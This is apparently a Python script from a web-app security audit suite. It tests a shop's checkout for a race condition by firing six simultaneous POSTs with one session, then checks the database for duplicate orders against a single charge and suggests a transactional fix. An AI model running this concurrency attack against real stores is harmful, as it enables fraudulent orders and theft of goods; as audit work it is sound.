"""Checkout race: several orders out of one cart and one balance.

This is the attack that made the most difference in my own report. Checkout reads
the cart, the balance and the stock, decides, and writes. If the requests arrive
together, each can decide against the same starting values.

The script fires six POSTs at the same instant, all with one session cookie, then
reads the database: orders created, credit debited, stock moved.

Run:
    python audit/attacks/checkout_race.py
"""

import os
import sys
import threading
import time

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import requests

from common import UA, run

QUESTIONS = [
    ('product', 'which product id should the racing orders buy?', '5',
     '5 is the Coffee Makers at $59.99'),
    ('quantity', 'how many units in the cart?', '4',
     'four units is $239.96, which one charge should cover'),
    ('requests', 'how many checkout requests should be fired at once?', '6',
     'two or more; six is what the report measured'),
]


def attack(app):
    answers = app.answers
    product = int(answers['product'])
    quantity = int(answers['quantity'])
    requests_at_once = max(2, int(answers['requests']))

    buyer = app.client()
    buyer_name = app.account(buyer, 'judy')
    buyer.post('/cart/add/%d' % product, {'quantity': str(quantity)})
    buyer.get('/checkout')

    before = {
        'credit': app.db('SELECT store_credit FROM users WHERE username=?',
                         (buyer_name,))[0]['store_credit'],
        'stock': app.db('SELECT stock FROM products WHERE id=?', (product,))[0]['stock'],
        'orders': app.db('SELECT COUNT(*) AS n FROM orders o JOIN users u ON u.id=o.user_id '
                         'WHERE u.username=?', (buyer_name,))[0]['n'],
    }

    cookie = buyer.session.cookies.get_dict()
    token = buyer.csrf
    results = []
    barrier = threading.Barrier(requests_at_once)

    def fire():
        session = requests.Session()
        session.headers['User-Agent'] = UA
        for key, value in cookie.items():
            session.cookies.set(key, value)
        try:
            barrier.wait(timeout=10)
        except threading.BrokenBarrierError:
            pass
        try:
            response = session.post(app.base_url + '/checkout',
                                    data={'csrf_token': token}, timeout=25,
                                    allow_redirects=True)
            results.append(response.status_code)
        except Exception as exc:                        # the failure is evidence too
            results.append(str(exc))

    threads = [threading.Thread(target=fire) for _ in range(requests_at_once)]
    for thread in threads:
        thread.start()
    for thread in threads:
        thread.join(30)

    after = {
        'credit': round(app.db('SELECT store_credit FROM users WHERE username=?',
                               (buyer_name,))[0]['store_credit'], 2),
        'stock': app.db('SELECT stock FROM products WHERE id=?', (product,))[0]['stock'],
        'orders': app.db('SELECT COUNT(*) AS n FROM orders o JOIN users u ON u.id=o.user_id '
                         'WHERE u.username=?', (buyer_name,))[0]['n'],
        'goods': round(app.db('SELECT COALESCE(SUM(o.total_amount),0) AS s FROM orders o '
                              'JOIN users u ON u.id=o.user_id WHERE u.username=?',
                              (buyer_name,))[0]['s'], 2),
    }
    charged = round(before['credit'] - after['credit'], 2)
    created = after['orders'] - before['orders']

    if created > 1 or (created >= 1 and charged < after['goods'] - 0.01):
        app.finding('Q1', 'six checkout requests at once',
                    '%d orders created, charged $%.2f once, stock %d -> %d'
                    % (created, charged, before['stock'], after['stock']),
                    fix='claim the cart with a DELETE and check the row count, debit the '
                        'balance with UPDATE ... WHERE store_credit >= total, and decrement '
                        'stock the same way, all in one transaction (app/routes/shop.py)',
                    method='POST', path='/checkout')
    else:
        app.blocked('Q1', 'six checkout requests at once',
                    '%d order created, charged $%.2f, stock %d -> %d'
                    % (created, charged, before['stock'], after['stock']),
                    method='POST', path='/checkout')

    app.info('Q2', 'what the six requests returned',
             'status codes: %s' % ', '.join(str(code) for code in results),
             method='POST', path='/checkout')


if __name__ == '__main__':
    sys.exit(run('checkout_race', 'Report 1, A1', 'Checkout race: one cart, many orders',
                 attack, questions=QUESTIONS))
